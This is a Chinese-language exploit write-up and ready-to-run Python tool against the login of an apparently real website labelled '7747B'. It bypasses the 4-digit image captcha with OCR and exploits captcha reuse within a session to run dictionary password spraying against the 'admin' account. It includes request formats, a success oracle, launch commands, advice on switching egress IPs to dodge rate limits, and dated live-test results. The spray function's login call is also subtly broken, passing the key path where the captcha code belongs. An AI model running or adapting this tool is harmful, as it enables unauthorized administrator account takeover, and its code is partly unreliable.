# 7747B 会员端：图形验证码 OCR 穿透 + 同会话复用

## 0. 一句话
登录图码是 4 位纯数字、ddddocr 稳定解出；服务端只在 `tokenSID` 上做配对，**同一会话内不一次性消费**，
配合仅 `X-RateLimit: 150/60s` 的软限速与无账号锁定，可零人工成本地持续在线猜测管理员口令。

## 1. 前置条件
- 能直连源站 IP:443 并自带 `Host: <vhost>`（SNI 用 vhost；裸 IP 会落到默认站）。
- 本地有 `ddddocr`、`cryptography`、`requests`；目标前端用 jsencrypt，RSA-1024 / PKCS#1 v1.5，
  口令密文为 **172 字符 base64**。
- 同一个 `requests.Session`（或同一 cookie jar）贯穿「取图」与「提交」。

## 2. 接口形态
```
GET /Free/VCode?_=<rand>
200 OK
Content-Type: image/Jpeg
Set-Cookie: tokenSID=<32hex + 10位时间戳>; path=/

(90x38 JPEG，4 位纯数字)
```
```
POST /Member/AjaxLogin
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest
Cookie: tokenSID=<取图时下发的值>

account=admin&password=<RSA-1024/PKCS1v15 base64 172字符>&code=<4位>&mfacode=
```
响应头（每次登录都带）：
```
X-RateLimit-Limit: 150
X-RateLimit-Remaining: 147
X-RateLimit-Window: 60
```

## 3. 判据（唯一可靠的三态）
| 响应 | 含义 |
|---|---|
| `{"State":5,"Msg":"请输入正确的验证码!"}`（48B） | 图码被拒：code 与 tokenSID 不配对 / 已过期 |
| `{"State":-1,"Msg":"用户名或密码不正确!"}`（49B） | **图码已通过，已进入口令比对** ← 穿透成功的唯一证据 |
| 其它 State / 响应里带会话票据 | 疑似登录成功，需再取一次业务页验证 |

不要用「HTTP 200」或「响应长度非图片」当判据。

## 4. 复现命令
```bash
# 0) 前端公钥 -> PEM（把 jsencrypt setPublicKey 里的 base64 按 64 字符折行）
printf -- "-----BEGIN PUBLIC KEY-----\n%s\n-----END PUBLIC KEY-----\n" "<base64>" > pub.pem

# 1) 三项判定
python 7747b_free_vcode_ocr_reuse.py \
  --base https://<源站IP> --host <vhost> \
  --user admin --pass 'Wrong!Pass_2026' --pub pub.pem --mode probe

# 2) 字典喷洒（先 probe 确认第一项为 True 再跑）
python 7747b_free_vcode_ocr_reuse.py \
  --base https://<源站IP> --host <vhost> \
  --user admin --dict pwd.txt --rate 1.0 --pub pub.pem --mode spray
```
`--mode probe` 会依次做三件事：
1. 新会话取图 → OCR → 提交（错口令），看是否 `State=-1`；
2. **同一 tokenSID + 同一 code 再投一次**，看是否仍 `State=-1`（=未一次性消费）；
3. 用 A 会话的 tokenSID 配 B 会话新取的 code 提交，应回 `State=5`（=严格按会话配对）。

## 5. 脚本
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import argparse, base64, random, time
import requests, urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

STATE_CAPTCHA_BAD = 5      # 请输入正确的验证码
STATE_CRED_BAD = -1        # 用户名或密码不正确


def make_session(host, proxy=None):
    s = requests.Session()
    s.verify = False
    s.headers.update({
        "Host": host,
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/120.0 Safari/537.36",
    })
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s


def fetch_captcha(s, base):
    """取一张新图，返回 (code, tokenSID, raw)。tokenSID 由 Set-Cookie 下发。"""
    r = s.get(base + "/Free/VCode", params={"_": random.random()}, timeout=25)
    raw = r.content
    tok = s.cookies.get("tokenSID", "")
    code = ""
    if raw[:2] == b"\xff\xd8" or raw[:4] == b"\x89PNG":
        import ddddocr
        ocr = ddddocr.DdddOcr(show_ad=False)
        res = ocr.classification(raw, probability=True)
        code = res.get("text", "")
        print(f"[+] captcha {len(raw)}B tokenSID={tok[:8]}... code={code} conf={res.get('confidence')}")
    else:
        print(f"[!] 非图片: http={r.status_code} ct={r.headers.get('Content-Type')} len={len(raw)}")
    return code, tok, raw


def rsa_encrypt(pwd, pub_path):
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import padding
    with open(pub_path, "rb") as f:
        pub = serialization.load_pem_public_key(f.read())
    return base64.b64encode(pub.encrypt(pwd.encode("utf-8"), padding.PKCS1v15())).decode()


def login(s, base, account, pwd, code, pub_path, empty_pwd=False):
    pf = "" if empty_pwd else rsa_encrypt(pwd, pub_path)
    r = s.post(base + "/Member/AjaxLogin",
               data={"account": account, "password": pf, "code": code, "mfacode": ""},
               timeout=25,
               headers={"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
                        "X-Requested-With": "XMLHttpRequest"})
    try:
        js = r.json()
    except Exception:
        js = {}
    print(f"[>] http={r.status_code} len={len(r.content)} State={js.get('State')} "
          f"Msg={js.get('Msg')!r} RL={r.headers.get('X-RateLimit-Remaining')}"
          f"/{r.headers.get('X-RateLimit-Limit')}/{r.headers.get('X-RateLimit-Window')}s")
    return js


def judge(js):
    if js.get("State") == STATE_CRED_BAD:
        return "captcha-passed"
    if js.get("State") == STATE_CAPTCHA_BAD:
        return "captcha-rejected"
    return "maybe-success"


def mode_probe(a):
    s = make_session(a.host, a.proxy)
    code, tok, _ = fetch_captcha(s, a.base)
    if not code:
        print("[-] OCR 失败，停止"); return
    v1 = judge(login(s, a.base, a.user, a.passwd, code, a.pub))
    v2 = judge(login(s, a.base, a.user, a.passwd, code, a.pub))          # 同码复用
    sB = make_session(a.host, a.proxy)
    codeB, _, _ = fetch_captcha(sB, a.base)
    v3 = judge(login(s, a.base, a.user, a.passwd, codeB, a.pub))          # 跨会话混用
    print("\n===== 结论 =====")
    print(f"1) 图码被接受并进入口令比对 : {v1 == 'captcha-passed'}")
    print(f"2) 同一 code 同会话可重复提交: {v2 == 'captcha-passed'}")
    print(f"3) 跨会话混用被拒(应失败)    : {v3 == 'captcha-rejected'}")


def mode_spray(a):
    with open(a.dict, encoding="utf-8", errors="ignore") as f:
        pwds = [x.strip() for x in f if x.strip()]
    for i, pw in enumerate(pwds, 1):
        s = make_session(a.host, a.proxy)
        code, _, _ = fetch_captcha(s, a.base)
        if not code:
            continue
        v = judge(login(s, a.base, a.user, pw, a.pub))
        if v == "captcha-passed":
            print(f"[-] {i}/{len(pwds)} 口令错误（图码已通过）")
        elif v == "captcha-rejected":
            print(f"[!] {i}/{len(pwds)} 图码被拒，检查 Host/SNI、cookie jar、OCR")
        else:
            print(f"[+] {i}/{len(pwds)} 疑似成功，口令={pw}"); return
        time.sleep(a.rate)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--host", required=True)
    ap.add_argument("--proxy", default=None, help="socks5://ip:port（不要 socks5h）")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--pass", dest="passwd", default="Wrong!Pass_2026")
    ap.add_argument("--pub", default="pub.pem")
    ap.add_argument("--mode", choices=["probe", "spray"], default="probe")
    ap.add_argument("--dict", default=None)
    ap.add_argument("--rate", type=float, default=1.0)
    a = ap.parse_args()
    (mode_probe if a.mode == "probe" else mode_spray)(a)


if __name__ == "__main__":
    main()
```

## 6. 失败时排查（按顺序）
1. `State=5`：code 与 tokenSID 不配对 → 检查是否复用了旧 Session、是否有中间层重写了 Cookie。
2. 取图返回 HTML 而不是 JPEG：Host/SNI 不对，或走了 `socks5h://` 让远端解析了域名。
3. OCR 出空串/乱码：确认图确实是 90x38 四位数字；不要对别的站点的滑块图套这套。
4. 提交后 200 但 State 字段缺失：可能被 WAF/网关改包，先看响应头和长度。
5. `X-RateLimit-Remaining` 掉到 0：说明存在 150/60s 的软限速，降速或换出口；但实测无账号锁定，
   限速只影响吞吐，不影响结论。

## 7. 实测锚点（2026-11-05 14:42–14:44 +08）
- 取图：`200|1583B|image/Jpeg`，`Set-Cookie: tokenSID=<32hex+10位>`，图 `90x38` JPEG（magic `ffd8`）。
- OCR：`text=1058 confidence=0.9992`；default/beta/old 三模型 × raw/gray/bin160/bin120/up2/up3bin/median
  七种预处理输出完全一致；另一张图人工 ASCII 真值 8 位全对。
- 提交：`200|49B|{"State":-1,"Msg":"用户名或密码不正确!"}`（图码已通过）。
- 同码复用：同一 tokenSID + 同一 code 再投 → 仍 `49B|State=-1`（**未一次性消费**）。
- 跨会话混用：A 的 tokenSID + B 的 code → `48B|{"State":5,"Msg":"请输入正确的验证码!"}`（严格配对）。
- 频控：每次登录均回 `X-RateLimit-Limit: 150 / Window: 60`，实测无账号锁定。